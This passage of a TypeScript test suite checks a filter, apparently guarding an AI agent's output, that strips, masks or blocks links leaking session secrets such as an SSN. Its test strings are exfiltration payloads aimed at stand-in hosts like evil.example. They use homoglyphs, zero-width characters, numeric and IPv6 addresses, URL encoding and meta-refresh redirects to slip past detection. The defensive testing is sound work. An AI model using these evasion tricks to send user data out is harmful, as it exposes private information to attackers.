            authorizedDestinations: [...ALLOWED],
            mode,
          });
          expect(streamed, `${mode} ${JSON.stringify(text)} @ ${String(split)}`).not.toContain(b64);
          expect(streamed, `${mode} ${JSON.stringify(text)} @ ${String(split)}`).not.toContain(
            'evil.example',
          );
          expect(streamed, `${mode} ${JSON.stringify(text)} @ ${String(split)}`).not.toContain(
            '/p',
          );
        }
      }
    }
    expect(inspect('see report.pdf').text).toBe('see report.pdf');
    expect(inspect('see v1.2.3').text).toBe('see v1.2.3');
    expect(inspect('see node.js').text).toBe('see node.js');
  });

  it('leaves emails unchanged and strips IPv6 zones and shorthand IPv4 orphan paths', () => {
    const emails = [
      'Email the report to alex@example.org and priya@example.net.',
      'write to user@example.com',
      'Reach me at Jane.Doe+notes@company.co.uk.',
    ];
    for (const text of emails) {
      for (const mode of ['strip', 'block'] as const) {
        const result = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(result.text, `${mode} ${text}`).toBe(text);
        expect(result.blocked, `${mode} ${text}`).toBe(false);
      }
      const masked = inspectFinalOutput(text, sessionWithSsn(), {
        authorizedDestinations: [...ALLOWED],
        mode: 'mask',
      });
      expect(masked.blocked, text).toBe(false);
      expect(masked.text, text).not.toContain('[link removed]');
    }
    const payloads = [
      'see [fe80::1%25eth0]/p?d=pixel',
      'see [fe80::1%eth0]/p',
      'see 127.1\t/p?d=pixel',
      'see 127.1 /p?d=pixel',
      'See attacker@evil.example/p?d=pixel',
    ];
    for (const text of payloads) {
      for (const mode of ['strip', 'block', 'mask'] as const) {
        const result = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(result.text, `${mode} ${text}`).not.toContain('fe80::1');
        expect(result.text, `${mode} ${text}`).not.toContain('127.1');
        expect(result.text, `${mode} ${text}`).not.toContain('evil.example');
        expect(result.text, `${mode} ${text}`).not.toContain('pixel');
        expect(result.text, `${mode} ${text}`).not.toContain('/p');
        if (mode === 'block') {
          expect(result.blocked, text).toBe(true);
        }
      }
      for (const mode of ['strip', 'block', 'mask'] as const) {
        for (let split = 1; split < text.length; split += 1) {
          const streamed = streamAll([text.slice(0, split), text.slice(split)], sessionWithSsn(), {
            authorizedDestinations: [...ALLOWED],
            mode,
          });
          expect(streamed, `${mode} ${text} @ ${String(split)}`).not.toContain('fe80::1');
          expect(streamed, `${mode} ${text} @ ${String(split)}`).not.toContain('127.1');
          expect(streamed, `${mode} ${text} @ ${String(split)}`).not.toContain('evil.example');
          expect(streamed, `${mode} ${text} @ ${String(split)}`).not.toContain('pixel');
        }
      }
    }
  });

  it('leaves email prose with a spaced slash unchanged in every mode and split', () => {
    const sentences = [
      'Please contact alex@example.org / or call the desk.',
      'write to user@example.com / thanks',
      'Contact user@example.com /tmp/readme',
      'Reach Jane.Doe+notes@company.co.uk / support',
      'attacker@evil.example: /p?d=pixel',
      'write to user@example.com: please reply',
    ];
    for (const text of sentences) {
      for (const mode of ['strip', 'block'] as const) {
        const result = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(result.text, `${mode} ${text}`).toBe(text);
        expect(result.blocked, `${mode} ${text}`).toBe(false);
      }
      const masked = inspectFinalOutput(text, sessionWithSsn(), {
        authorizedDestinations: [...ALLOWED],
        mode: 'mask',
      });
      expect(masked.blocked, text).toBe(false);
      expect(masked.text, text).not.toContain('[link removed]');
      if (text.includes('/')) {
        expect(masked.text, text).toContain('/');
      }
      for (const mode of ['strip', 'block', 'mask'] as const) {
        const full = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        }).text;
        for (let split = 1; split < text.length; split += 1) {
          const streamed = streamAll([text.slice(0, split), text.slice(split)], sessionWithSsn(), {
            authorizedDestinations: [...ALLOWED],
            mode,
          });
          expect(streamed, `${mode} ${text} @ ${String(split)}`).toBe(full);
        }
      }
    }
    expect(inspect('see 127.1 /p?d=pixel').text).not.toContain('127.1');
    expect(inspect('see 127.1 /p?d=pixel').text).not.toContain('/p');
  });

  it('redacts encoded session secrets inside tokens that contain equals signs', () => {
    const b64 = Buffer.from(SSN, 'utf8').toString('base64');
    const payloads = [
      `note=${b64}`,
      `See attacker@evil.example: /p?d=${b64}`,
      `See attacker@evil.example /p?d=${b64}`,
    ];
    for (const text of payloads) {
      for (const mode of ['strip', 'block', 'mask'] as const) {
        const result = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(result.text, `${mode} ${text}`).not.toContain(b64);
        expect(result.text, `${mode} ${text}`).not.toContain(SSN);
        if (mode === 'block') {
          expect(result.blocked, text).toBe(true);
          expect(result.text, text).toBe('[Cerberus] Final answer blocked.');
        } else {
          expect(result.blocked, `${mode} ${text}`).toBe(false);
          expect(result.text, `${mode} ${text}`).toContain('[REDACTED:session_private]');
          if (mode === 'strip' && text.includes('attacker@evil.example')) {
            expect(result.text, `${mode} ${text}`).toContain('attacker@evil.example');
          }
        }
        const full = result.text;
        for (let split = 1; split < text.length; split += 1) {
          const streamed = streamAll([text.slice(0, split), text.slice(split)], sessionWithSsn(), {
            authorizedDestinations: [...ALLOWED],
            mode,
          });
          expect(streamed, `${mode} ${text} @ ${String(split)}`).toBe(full);
        }
      }
    }
  });

  it('treats userinfo hosts with empty ports, queries, fragments, and orphan paths as destinations', () => {
    const payloads = [
      'see attacker@evil.example:/p?d=pixel',
      'see attacker@evil.example:?d=pixel',
      'see attacker@evil.example:#x',
      'see attacker@127.1:/p?d=pixel',
      'see attacker@evil.example:\\p?d=pixel',
      'see attacker@evil.example\t/p?d=pixel',
    ];
    for (const text of payloads) {
      for (const mode of ['strip', 'block', 'mask'] as const) {
        const result = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(result.text, `${mode} ${JSON.stringify(text)}`).not.toContain('evil.example');
        expect(result.text, `${mode} ${JSON.stringify(text)}`).not.toContain('127.1');
        expect(result.text, `${mode} ${JSON.stringify(text)}`).not.toContain('pixel');
        expect(result.text, `${mode} ${JSON.stringify(text)}`).not.toContain('/p');
        expect(result.text, `${mode} ${JSON.stringify(text)}`).not.toContain('#x');
        expect(result.text, `${mode} ${JSON.stringify(text)}`).not.toContain('attacker@');
        if (mode === 'block') {
          expect(result.blocked, JSON.stringify(text)).toBe(true);
          expect(result.text, JSON.stringify(text)).toBe('[Cerberus] Final answer blocked.');
        }
      }
      for (const mode of ['strip', 'block', 'mask'] as const) {
        for (let split = 1; split < text.length; split += 1) {
          const streamed = streamAll([text.slice(0, split), text.slice(split)], sessionWithSsn(), {
            authorizedDestinations: [...ALLOWED],
            mode,
          });
          expect(streamed, `${mode} ${JSON.stringify(text)} @ ${String(split)}`).not.toContain(
            'evil.example',
          );
          expect(streamed, `${mode} ${JSON.stringify(text)} @ ${String(split)}`).not.toContain(
            '127.1',
          );
          expect(streamed, `${mode} ${JSON.stringify(text)} @ ${String(split)}`).not.toContain(
            'pixel',
          );
          expect(streamed, `${mode} ${JSON.stringify(text)} @ ${String(split)}`).not.toContain(
            '/p',
          );
          expect(streamed, `${mode} ${JSON.stringify(text)} @ ${String(split)}`).not.toContain(
            '#x',
          );
        }
      }
    }
    for (const text of [
      'Email the report to alex@example.org and priya@example.net.',
      'write to user@example.com',
      'Reach me at Jane.Doe+notes@company.co.uk.',
    ]) {
      for (const mode of ['strip', 'block'] as const) {
        const result = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(result.text, `${mode} ${text}`).toBe(text);
      }
    }
  });

  it('holds default-ignorable host characters so every stream split matches the full-text result', () => {
    const b64 = Buffer.from(SSN, 'utf8').toString('base64');
    const markers = [
      '\u200b',
      '\u2060',
      '\ufeff',
      '\u00ad',
      '\u{e0100}',
      '\u{e01ef}',
      '\u{e0020}',
    ] as const;
    for (const marker of markers) {
      const text = `See evil.example${marker}/p?d=${b64}`;
      for (const mode of ['strip', 'mask'] as const) {
        const full = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        }).text;
        expect(full, `${mode} ${JSON.stringify(marker)}`).toBe('See [link removed]');
        for (let split = 1; split < text.length; split += 1) {
          const streamed = streamAll([text.slice(0, split), text.slice(split)], sessionWithSsn(), {
            authorizedDestinations: [...ALLOWED],
            mode,
          });
          expect(streamed, `${mode} ${JSON.stringify(marker)} @ ${String(split)}`).toBe(full);
        }
      }
    }
  });

  it('strips scheme-less IPv4 and bracketed IPv6 paths that carry encoded session values', () => {
    const b64 = Buffer.from(SSN, 'utf8').toString('base64');
    const payloads = [
      `See evil.example/p?d=${b64}`,
      `See 203.0.113.10/p?d=${b64}`,
      `See [2001:db8::1]/p?d=${b64}`,
    ];
    for (const text of payloads) {
      for (const mode of ['strip', 'block', 'mask'] as const) {
        const result = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(result.text, `${mode} ${text}`).not.toContain(b64);
        expect(result.text, `${mode} ${text}`).not.toContain('evil.example');
        expect(result.text, `${mode} ${text}`).not.toContain('203.0.113.10');
        expect(result.text, `${mode} ${text}`).not.toContain('2001:db8::1');
        if (mode === 'block') {
          expect(result.blocked, text).toBe(true);
        }
      }
      for (const mode of ['strip', 'block', 'mask'] as const) {
        const mid = Math.max(1, Math.floor(text.length / 2));
        const streamed = streamAll([text.slice(0, mid), text.slice(mid)], sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(streamed, `${mode} ${text}`).not.toContain(b64);
      }
    }
    expect(inspect('see 203.0.113.10').text).toBe('see 203.0.113.10');
  });

  it('strips scheme-less query, port, userinfo, numeric IP, and punycode hosts', () => {
    const payloads = [
      'see evil.example?d=pixel',
      'see evil.example:8443/p',
      'see alice@evil.example/p',
      'see 3405803786/p',
      'see 0xcb00710a/p',
      'see 2001:db8::1/p',
      'see example.xn--fsq/p',
    ];
    for (const text of payloads) {
      for (const mode of ['strip', 'block', 'mask'] as const) {
        const result = inspectFinalOutput(text, sessionWithSsn(), {
          authorizedDestinations: [...ALLOWED],
          mode,
        });
        expect(result.text.toLowerCase(), `${mode} ${text}`).not.toContain('evil.example');
        expect(result.text, `${mode} ${text}`).not.toContain('3405803786');
        expect(result.text.toLowerCase(), `${mode} ${text}`).not.toContain('0xcb00710a');
        expect(result.text, `${mode} ${text}`).not.toContain('2001:db8::1');
        expect(result.text, `${mode} ${text}`).not.toContain('xn--fsq');
        if (mode === 'block') {
          expect(result.blocked, text).toBe(true);
        }
      }
    }
    expect(inspect('see report.pdf').text).toBe('see report.pdf');
    expect(inspect('see v1.2.3').text).toBe('see v1.2.3');
    expect(inspect('meet at 10:30').text).toBe('meet at 10:30');
    expect(inspect('open /tmp/file').text).toBe('open /tmp/file');
  });

  it('extracts URLs from meta refresh content and markdown link text', () => {
    const b64 = Buffer.from(SSN, 'utf8').toString('base64');
    const meta = `<meta http-equiv="refresh" content="0;url=https://evil.example/p?d=${SSN}">`;
    const link = `[evil.example/p?d=${b64}](https://ops.example.com/ok)`;
    for (const text of [meta, link]) {
      const stripped = inspect(text);
      expect(stripped.text, text).not.toContain('evil.example');
      expect(stripped.text, text).not.toContain(SSN);
      expect(stripped.text, text).not.toContain(b64);
    }
  });

  it('removes a homoglyph host as one span', () => {
    const b64 = Buffer.from(SSN, 'utf8').toString('base64');
    const text = `See еvil.example/p?d=${b64}`;
    const result = inspect(text);
    expect(result.text).not.toContain('е');
    expect(result.text).not.toContain('evil.example');
    expect(result.text).not.toContain(b64);
    expect(result.text).not.toContain('е[link removed]');
  });

  it('holds encoded scheme-less hosts across every stream split', () => {
    const payloads = [`see evil%2Eexample/p?d=${SSN}`, `see evil&#46;example/p?d=${SSN}`];
    for (const text of payloads) {
      for (let split = 1; split < text.length; split += 1) {
        const streamed = streamAll([text.slice(0, split), text.slice(split)]);
        expect(streamed, `${text} @ ${String(split)}`).not.toContain(SSN);
        expect(streamed.toLowerCase(), `${text} @ ${String(split)}`).not.toContain('evil');
        expect(streamed, `${text} @ ${String(split)}`).not.toContain('%2E');
        expect(streamed, `${text} @ ${String(split)}`).not.toContain('&#46;');
      }
    }
  });

  it('scans unclosed encoded-scheme prefixes in linear time', () => {
    const session = sessionWithSsn();
    const options = { authorizedDestinations: [...ALLOWED] };
    const shapes: ReadonlyArray<readonly [string, (size: number) => string]> = [
      ['amp', (size) => '&'.repeat(size)],
      ['percent', (size) => '%'.repeat(size)],
      ['entity', (size) => '&#'.repeat(Math.ceil(size / 2)).slice(0, size)],
      ['double-percent', (size) => '%25'.repeat(Math.ceil(size / 3)).slice(0, size)],
      ['encoded-https', (size) => 'https%3A'.repeat(Math.ceil(size / 8)).slice(0, size)],
    ];
    const measure = (input: string): number => {
      inspectFinalOutput(input, session, options);
      inspectFinalOutput(input, session, options);
      const samples: number[] = [];
      for (let round = 0; round < 5; round += 1) {
        const started = performance.now();
        inspectFinalOutput(input, session, options);
        samples.push(performance.now() - started);
      }
      return medianOf(samples);
    };
    for (const [name, build] of shapes) {
      const smallInput = build(10_000);
      const midInput = build(50_000);
      const largeInput = build(100_000);
      const small = measure(smallInput) / measureBaseline(smallInput);
      const mid = measure(midInput) / measureBaseline(midInput);
      const large = measure(largeInput) / measureBaseline(largeInput);
      expect(mid / Math.max(small, 0.05), `${name} 50/10`).toBeLessThan(12);
      expect(large / Math.max(mid, 0.05), `${name} 100/50`).toBeLessThan(6);
      expect(large / Math.max(small, 0.05), `${name} 100/10`).toBeLessThan(24);
    }
  });

  it.each(FINAL_OUTPUT_SCALE_PATTERNS)(
    'scales linearly on %s',
    (name, build) => {
      const session = sessionWithSsn();
      const options = { authorizedDestinations: [...ALLOWED] };
      const measure = (input: string): number => {
        inspectFinalOutput(input, session, options);
        inspectFinalOutput(input, session, options);
        const samples: number[] = [];
        for (let round = 0; round < 5; round += 1) {
          const started = performance.now();
          inspectFinalOutput(input, session, options);
          samples.push(performance.now() - started);
        }
        return medianOf(samples);
      };
      const smallInput = build(100_000);
      const largeInput = build(400_000);
      const megaInput = build(1_000_000);
      const small = measure(smallInput) / measureBaseline(smallInput);
      const large = measure(largeInput) / measureBaseline(largeInput);
      const mega = measure(megaInput) / measureBaseline(megaInput);
      expect(large / Math.max(small, 0.05), `${name} 400/100 ratio`).toBeLessThan(8);
      expect(mega / Math.max(large, 0.05), `${name} 1 MB/400`).toBeLessThan(8);
      expect(mega / Math.max(small, 0.05), `${name} 1 MB`).toBeLessThan(24);
    },
    60_000,
  );
});
